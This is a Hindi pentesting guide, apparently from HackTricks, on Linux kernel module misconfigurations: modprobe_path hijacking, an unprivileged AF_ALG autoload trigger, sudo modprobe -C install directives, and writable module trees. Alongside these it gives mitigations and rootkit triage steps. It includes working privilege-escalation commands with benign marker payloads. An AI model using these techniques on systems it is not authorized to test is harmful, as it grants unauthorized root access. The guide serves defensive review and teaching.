# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>कर्नेल मॉड्यूल और modprobe का दुरुपयोग

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>कर्नेल मॉड्यूल और मॉड्यूल-लोडिंग की गलत कॉन्फ़िगरेशन

Linux विशेषाधिकार-वृद्धि की समीक्षा के दौरान कर्नेल मॉड्यूल समर्थन एक उच्च-प्रभाव वाला क्षेत्र है। हर unsigned-module संदेश को अपने-आप में शोषण योग्य न मानें, बल्कि इसका उपयोग व्यावहारिक सवालों के जवाब पाने के लिए करें।<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- क्या मौजूदा उपयोगकर्ता `sudo`, क्षमताओं या किसी लिखने योग्य हेल्पर पथ के ज़रिए मॉड्यूल लोड कर सकता है?
- क्या मॉड्यूल लोडिंग अब भी सक्षम है?
- क्या मॉड्यूल हस्ताक्षर प्रवर्तन अक्षम है?
- क्या मॉड्यूल निर्देशिकाएँ, मॉड्यूल फ़ाइलें या `modprobe.d` कॉन्फ़िगरेशन पथ लिखने योग्य हैं?<sup>[[16]](#references)</sup>
- क्या यह पुष्टि करने के लिए कर्नेल लॉग पढ़े जा सकते हैं कि क्या हुआ?

त्वरित प्रारंभिक जाँच में मॉड्यूल स्थिति, हस्ताक्षर, लॉगिंग और मॉड्यूल ट्री की निम्नलिखित जाँचें शामिल हैं।<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` का अर्थ है कि मॉड्यूल न तो लोड किए जा सकते हैं, न ही अनलोड; और रीबूट होने तक इस मान को `0` पर रीसेट नहीं किया जा सकता।<sup>[[1]](#references)</sup>
- कर्नेल कमांड लाइन पर `module.sig_enforce=1` या `CONFIG_MODULE_SIG_FORCE=y` होने पर मान्य रूप से हस्ताक्षरित मॉड्यूल आवश्यक होते हैं; अन्यथा, unsigned मॉड्यूल लोड हो सकते हैं और कर्नेल को taint कर सकते हैं।<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` में `dmesg` पर कोई प्रतिबंध नहीं होता; जब इसका मान `1` हो, तो पहुँच के लिए `CAP_SYSLOG` आवश्यक है।<sup>[[1]](#references)</sup>
- `/lib/modules/$(uname -r)/` के भीतर लिखने योग्य पथ खतरनाक हैं, क्योंकि मॉड्यूल लोड करते समय `modprobe` इस ट्री और इसके निर्भरता डेटा को खोजता है।<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>मॉड्यूल लोड करना और कर्नेल आउटपुट पढ़ना

यदि आपके पास स्थानीय मॉड्यूल लोड करने की वैध अनुमति है, तो `insmod` आपके द्वारा दी गई सटीक `.ko` फ़ाइल डालता है। लोडिंग के दौरान मॉड्यूल का init फ़ंक्शन चलता है, और `printk()` से लिखे गए संदेश कर्नेल लॉग बफ़र में जाते हैं, जिसे आम तौर पर `dmesg` से पढ़ा जाता है।<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

समीक्षा की एक न्यूनतम कार्यप्रणाली में मेटाडेटा देखने के लिए `modinfo`, मॉड्यूल लोड और हटाने के लिए `insmod` और `rmmod`, लोड की स्थिति की पुष्टि के लिए `lsmod`, और कर्नेल लॉग देखने के लिए `dmesg` का उपयोग होता है।<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

यदि `sudo -l` से `insmod`, `modprobe` या उनके किसी रैपर की अनुमति मिलती है, तो इसे गंभीर मानें: `sudo -l` चलाने वाले उपयोगकर्ता के विशेषाधिकारों की सूची दिखाता है, और कर्नेल मॉड्यूल लोड करने के लिए `CAP_SYS_MODULE` आवश्यक है। सीधे क्षमता-आधारित तरीकों के लिए [Linux क्षमताएँ](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) देखें।<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>sudo द्वारा अनुमत `insmod`

किसी उपयोगकर्ता को `insmod` चलाने की अनुमति देने वाला sudo नियम, किसी सामान्य प्रशासनिक हेल्पर को अनुमति देने के बराबर नहीं है। मॉड्यूल का इनिशियलाइज़ेशन कोड डालने की प्रक्रिया के हिस्से के रूप में चलता है, इसलिए समीक्षा का व्यावहारिक प्रश्न यह है कि क्या यह उपयोगकर्ता लोड किए जा रहे मॉड्यूल को चुन या संशोधित कर सकता है।<sup>[[3]](#references)</sup>

निम्न सामान्य समीक्षा-प्रवाह संभावित मॉड्यूल के निरीक्षण, लोडिंग, स्थिति, लॉग और हटाने की जाँचों को दोहराता है।<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

यदि उपयोगकर्ता कोई भी `.ko` फ़ाइल दे सकता है, तो अधिकृत आकलन में इस नियम को पूरे सिस्टम से समझौते के बराबर मानना चाहिए। अधिक सुरक्षित परिचालन तरीका यह है कि sudo के ज़रिए मॉड्यूल लोड करने का अधिकार न सौंपें; यदि यह अपरिहार्य हो, तो सटीक पथ, स्वामित्व, अनुमतियाँ, हस्ताक्षर नीति और हटाने की कार्यप्रणाली सीमित करें।<sup>[[3]](#references)[[10]](#references)</sup>

नियंत्रित लैब में मॉड्यूल बनाने के एक अहानिकर तरीके के लिए, नीचे एक न्यूनतम स्रोत और Makefile दिखाए गए हैं; `make -C /lib/modules/$(uname -r)/build M=$PWD` का रूप बाहरी मॉड्यूल के लिए कर्नेल के दस्तावेज़ीकृत kbuild कार्यप्रवाह का पालन करता है।<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

केवल अधिकृत लैब में ही बनाएँ और लोड करें; kbuild बाहरी मॉड्यूल बनाता है और लोड/हटाने वाले कमांड कर्नेल मॉड्यूल इंटरफ़ेस का उपयोग करते हैं।<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>`kernel.modprobe` / `modprobe_path` के दुरुपयोग की जाँच

`kernel.modprobe` उस यूज़रस्पेस हेल्पर का नाम बताता है जिसे मॉड्यूल ऑटोलोड अनुरोधों के लिए कर्नेल चलाता है; यह sysctl स्पष्ट रूप से मॉड्यूल डालने पर नहीं, बल्कि ऑटोलोडिंग पर असर डालता है। यदि कोई हमलावर इसे ऐसे लिखने-योग्य निष्पादन योग्य पथ पर बदल सके और मॉड्यूल अनुरोध शुरू कर सके, तो वह हेल्पर विशेषाधिकार-प्राप्त कोड चलाने का रास्ता बन जाता है। इसे खाली स्ट्रिंग पर सेट करने से ऑटोलोड अनुरोध अक्षम हो जाते हैं; यदि `CONFIG_STATIC_USERMODEHELPER=y` है, तो कोई गैर-खाली मान, संकलन के समय निर्धारित स्थिर हेल्पर पथ से बदल दिया जाता है।<sup>[[1]](#references)</sup>

कर्नेल sysctl इंटरफ़ेस के माध्यम से मौजूदा हेल्पर पथ जाँचें और लक्ष्य की स्वामित्व जानकारी तथा अनुमतियाँ देखें।<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

जाँचें कि क्या sysctl, सौंपे गए sudo नियमों या फ़ाइल क्षमताओं को प्रभावित किया जा सकता है।<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

नीचे दिया गया पैटर्न केवल लैब के लिए है: यह हेल्पर पथ बदलता है और दस्तावेज़ीकृत मॉड्यूल-ऑटोलोड अनुरोध शुरू करता है; इसका उपयोग केवल पृथक, अधिकृत सिस्टम पर करें।<sup>[[1]](#references)</sup>

मौजूदा Linux कर्नेल पर, सामान्य ट्रिगर के रूप में किसी अनजान निष्पादन योग्य का उपयोग न करें: पुराने कस्टम बाइनरी-फ़ॉर्मैट मॉड्यूल ऑटोलोडिंग को Linux 6.14 में हटा दिया गया था, जबकि कर्नेल दस्तावेज़ों में अनजान फ़ाइलसिस्टम प्रकार को मॉड्यूल-ऑटोलोड अनुरोध का एक रास्ता बताया गया है।<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

सुरक्षा-कठोर किए गए सिस्टम पर, यदि अनुमतियाँ `kernel.modprobe` में गैर-विशेषाधिकार-प्राप्त उपयोगकर्ताओं के लिखने पर रोक लगाती हैं, हेल्पर पथ लिखने योग्य नहीं है, या मॉड्यूल ऑटोलोडिंग अक्षम है, तो यह विफल होना चाहिए।<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>गैर-विशेषाधिकार-प्राप्त AF_ALG ऑटोलोड ट्रिगर

ऊपर दिया गया फ़ाइलसिस्टम ट्रिगर विशेषाधिकार-प्राप्त `mount` का उपयोग करता है।<sup>[[1]](#references)</sup> जहाँ AF_ALG सॉकेट उपलब्ध हों, गैर-विशेषाधिकार-प्राप्त कॉलर इसके बजाय किसी को जानबूझकर गैर-मौजूद प्रकार से बाँध सकता है।<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` फिर `algif-<type>` के लिए `request_module()` के माध्यम से अनुरोध करता है, जो कॉन्फ़िगर किए गए मॉड्यूल हेल्पर को चलाता है।<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Linux 6.14 में पुराने अज्ञात-बाइनरी-फ़ॉर्मैट ऑटोलोडिंग को हटाए जाने के बाद भी यह काम करता है। ऑटोलोडिंग।<sup>[[11]](#references)[[17]](#references)</sup> `bind()` का विफल होना अपेक्षित है, क्योंकि प्रकार मौजूद नहीं है; सॉकेट के रिटर्न मान के बजाय हेल्पर के प्रभाव की जाँच करें।<sup>[[17]](#references)[[18]](#references)</sup>

अधिकृत लैब में, पहले नियंत्रित हेल्पर या `modprobe.d` नियम की व्यवस्था करें, फिर `sudo` या `CAP_SYS_MODULE` के बिना एक अनुरोध ट्रिगर करें।<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ AF_ALG `(type, name)` बाइंड ट्यूपल स्वीकार करता है।<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

इस रास्ते के लिए उपयोग योग्य AF_ALG सॉकेट और गैर-खाली `kernel.modprobe` आवश्यक हैं।<sup>[[1]](#references)[[18]](#references)</sup> जिन कर्नेल में `/proc/sys/crypto/af_alg_restrict` मौजूद है, उनमें मान `2` AF_ALG सॉकेट बनाने को अक्षम करता है; मान `1` एल्गोरिदम को सीमित करता है, लेकिन `alg_bind()` में गैर-मौजूद प्रकार के अनुरोध को नहीं रोकता।<sup>[[18]](#references)[[21]](#references)</sup> कोई LSM हेल्पर चलाए जाने से पहले मॉड्यूल अनुरोध को अस्वीकार कर सकता है।<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>लिखने योग्य `modprobe.d` कॉन्फ़िगरेशन और `sudo modprobe -C`

मॉड्यूल का पता लगाने से पहले, `modprobe` प्राथमिकता क्रम में कॉन्फ़िगरेशन डायरेक्टरी से `.conf` फ़ाइलें पढ़ता है, जैसे `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` और `/lib/modprobe.d`। उच्च-प्राथमिकता वाली डायरेक्टरी में समान नाम की फ़ाइल, निम्न-प्राथमिकता वाली फ़ाइल को छिपा देती है। इससे भी महत्वपूर्ण बात यह है कि `install <module> <command>` निर्देश उस मॉड्यूल को डालने के **बजाय** मनमाना शेल कमांड चलाता है। इसलिए, लिखने योग्य कॉन्फ़िगरेशन पथ बाद में विशेषाधिकार-प्राप्त `modprobe` चलाने वाले की पहचान के तहत कमांड चलाने का विलंबित रास्ता बन सकता है; कर्नेल मॉड्यूल हस्ताक्षर प्रवर्तन इस यूज़रस्पेस कमांड को प्रमाणित नहीं करता।<sup>[[16]](#references)</sup>

डायरेक्टरी और फ़ाइलों की अनुमतियों का ऑडिट करें, फिर प्रभावी कॉन्फ़िगरेशन की जाँच करें। `modprobe -n -v` रिज़ॉल्यूशन की समीक्षा के लिए सुरक्षित है, क्योंकि ड्राई-रन मोड न तो मॉड्यूल डालता है और न ही कोई `install`/`remove` कमांड चलाता है। पुराने `--showconfig` रूप के बजाय `modprobe -c` को प्राथमिकता दें; kmod के मौजूदा दस्तावेज़ों के अनुसार kmod 36 के बाद इसे हटाया जाना है।<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

`modprobe` के लिए बिना पाबंदी वाला sudo नियम शोषण योग्य है, भले ही मनमानी `.ko` फ़ाइलें हस्ताक्षर सत्यापन से पास न हो सकें: `-C` हमलावर के नियंत्रण वाली कॉन्फ़िगरेशन डायरेक्टरी चुनता है, जहाँ से sudo द्वारा शुरू की गई प्रक्रिया `install` कमांड चला सकती है।<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

यदि कर्नेल के हेल्पर को दिखाई देने वाली `modprobe.d` डायरेक्टरी लिखने योग्य है, तो वही [AF_ALG ऑटोलोड ट्रिगर](#unprivileged-af_alg-autoload-trigger) तुरंत `install algif-htprobe` निर्देश चला सकता है, किसी व्यवस्थापक द्वारा `modprobe` चलाए जाने की प्रतीक्षा किए बिना।<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> अधिकृत लैब के लिए, लिखने योग्य `.conf` फ़ाइल में एक अहानिकर मार्कर कमांड रखें, `modprobe -n -v algif-htprobe` से रिज़ॉल्यूशन की पुष्टि करें, और फिर ऊपर दिया गया ट्रिगर चलाएँ।<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` और मॉड्यूल हस्ताक्षर प्रवर्तन मॉड्यूल को डालने से रोकते हैं, इस यूज़रस्पेस `install` कमांड को नहीं; खाली `kernel.modprobe` या अवरुद्ध AF_ALG पथ इस ऑटोलोड मार्ग को रोकता है।<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

न्यूनीकरण के लिए, sudo के माध्यम से तर्कों पर कोई पाबंदी न रखने वाला `modprobe` अधिकार न दें, सभी कॉन्फ़िगरेशन डायरेक्टरियों का स्वामित्व root के पास रखें और उन्हें लिखने योग्य न होने दें, तथा अप्रत्याशित `install`/`remove` निर्देशों की समीक्षा करें। जब किसी विश्वसनीय प्रशासनिक कार्यप्रवाह में एक मॉड्यूल के लिए ऐसे निर्देशों को अनदेखा करना आवश्यक हो, तो `modprobe --ignore-install` उस नामित मॉड्यूल के लिए उन्हें अनदेखा करता है, लेकिन निर्भरताओं के अपने कमांड हो सकते हैं।<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>लिखने योग्य `/lib/modules` की समीक्षा

लिखने योग्य मॉड्यूल डायरेक्टरियाँ मॉड्यूल बदलने, दुर्भावनापूर्ण मॉड्यूल रखने या ऑटोलोड का दुरुपयोग करने की अनुमति दे सकती हैं—यह इस पर निर्भर करता है कि बाद में `modprobe` कैसे चलाया जाता है; `modprobe` `/lib/modules/$(uname -r)` में खोजता है और मॉड्यूल का रिज़ॉल्यूशन करते समय निर्भरता डेटा का उपयोग करता है।<sup>[[8]](#references)</sup>

सक्रिय कर्नेल रिलीज़ की मॉड्यूल ट्री के अंतर्गत लिखने योग्य मॉड्यूल फ़ाइलों तथा निर्भरता/उपनाम मेटाडेटा की समीक्षा करें।<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

यदि आपको लिखने योग्य मॉड्यूल सामग्री मिले, तो जाँचें कि `modprobe` निर्भरताओं का रिज़ॉल्यूशन कैसे करता है और `modinfo` मॉड्यूल मेटाडेटा की रिपोर्ट कैसे देता है।<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

रक्षात्मक नोट:

- `/lib/modules` का स्वामित्व `root:root` के पास रखें और इसे उपयोगकर्ताओं के लिए लिखने योग्य न होने दें।<sup>[[8]](#references)</sup>
- जहाँ परिचालन की दृष्टि से संभव हो, बूट के बाद `kernel.modules_disabled=1` सेट करें।<sup>[[1]](#references)</sup>
- जिन सिस्टमों में लोड किए जा सकने वाले मॉड्यूल आवश्यक हैं, वहाँ मॉड्यूल हस्ताक्षर लागू करें।<sup>[[2]](#references)</sup>
- `/proc/sys/kernel/modprobe`, `/lib/modules` और `modprobe.d` कॉन्फ़िगरेशन डायरेक्टरियों में लिखे जाने की निगरानी करें; साथ ही अप्रत्याशित `insmod`/`modprobe` निष्पादन पर भी नज़र रखें।<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>मॉड्यूल-आधारित रूटकिट की प्रारंभिक जाँच

दुर्भावनापूर्ण मॉड्यूल प्रक्रियाओं और फ़ाइलों को छिपाने, ट्रैफ़िक को दूसरी ओर मोड़ने या गोपनीय जानकारियाँ हासिल करने के लिए सिस्टम कॉल, VFS या `/proc` दृश्यों, नेटवर्क पथों या क्रेडेंशियल जाँचों में हुक लगा सकता है। यह `lsmod` द्वारा दिखाई जाने वाली मॉड्यूल सूची से स्वयं को हटा भी सकता है। स्थायित्व `modprobe.d` के उपनामों या install नियमों, `/etc/modules-load.d`, systemd यूनिट, initramfs सामग्री या किसी वैध `.ko` फ़ाइल को बदलने से मिल सकता है। सामान्य `lsmod` परिणाम उपयोगी साक्ष्य है, लेकिन कर्नेल-स्तरीय सेंधमारी कर्नेल द्वारा दी गई सूचियों को अविश्वसनीय बना सकती है। लोड किए गए मॉड्यूल, डिस्क पर मौजूद फ़ाइलों, बूट कॉन्फ़िगरेशन, मॉड्यूल लोड लॉग और विश्वसनीय बाहरी टेलीमेट्री का मिलान करें।

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

अप्रत्याशित मॉड्यूल नामों, पथों, निर्भरताओं, हस्ताक्षरों और लोड होने में लगने वाले समय की समीक्षा करें। कर्नेल टेंट और अहस्ताक्षरित मॉड्यूल के संदेश संकेत हैं, रूटकिट का प्रमाण नहीं। यदि रूटकिट का संदेह हो, तो लाइव कर्नेल आउटपुट पर भरोसा करने से पहले किसी विश्वसनीय इमेज या रिकवरी परिवेश से साक्ष्य एकत्र करें। [कर्नेल भेद्यता आकलन](kernel-vulnerability-assessment.md) पृष्ठ में कॉन्फ़िगरेशन और डायग्नोस्टिक एक्सपोज़र शामिल हैं, जिनमें tracefs और पिन किए गए BPF ऑब्जेक्ट भी शामिल हैं।



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [/proc/sys/kernel/ के लिए दस्तावेज़ — Linux Kernel दस्तावेज़](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [कर्नेल मॉड्यूल साइनिंग सुविधा — Linux Kernel दस्तावेज़](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [ड्राइवर की मूल बातें — Linux Kernel दस्तावेज़](https://docs.kernel.org/driver-api/basics.html)
- [6] [printk के साथ संदेश लॉग करना — Linux Kernel दस्तावेज़](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [बाहरी मॉड्यूल बनाना — Linux Kernel दस्तावेज़](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [टैग 'execve-v6.14-rc1' मर्ज करें — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Linux मैनुअल पृष्ठ](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [modprobe_path तकनीक को पुनर्जीवित करना: search_binary_handler() पैच पर काबू पाना — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [AF_ALG बाइंड और मॉड्यूल अनुरोध — Linux कर्नेल स्रोत](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [मॉड्यूल हेल्पर आमंत्रण — Linux कर्नेल स्रोत](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Python दस्तावेज़](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Linux कर्नेल दस्तावेज़](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
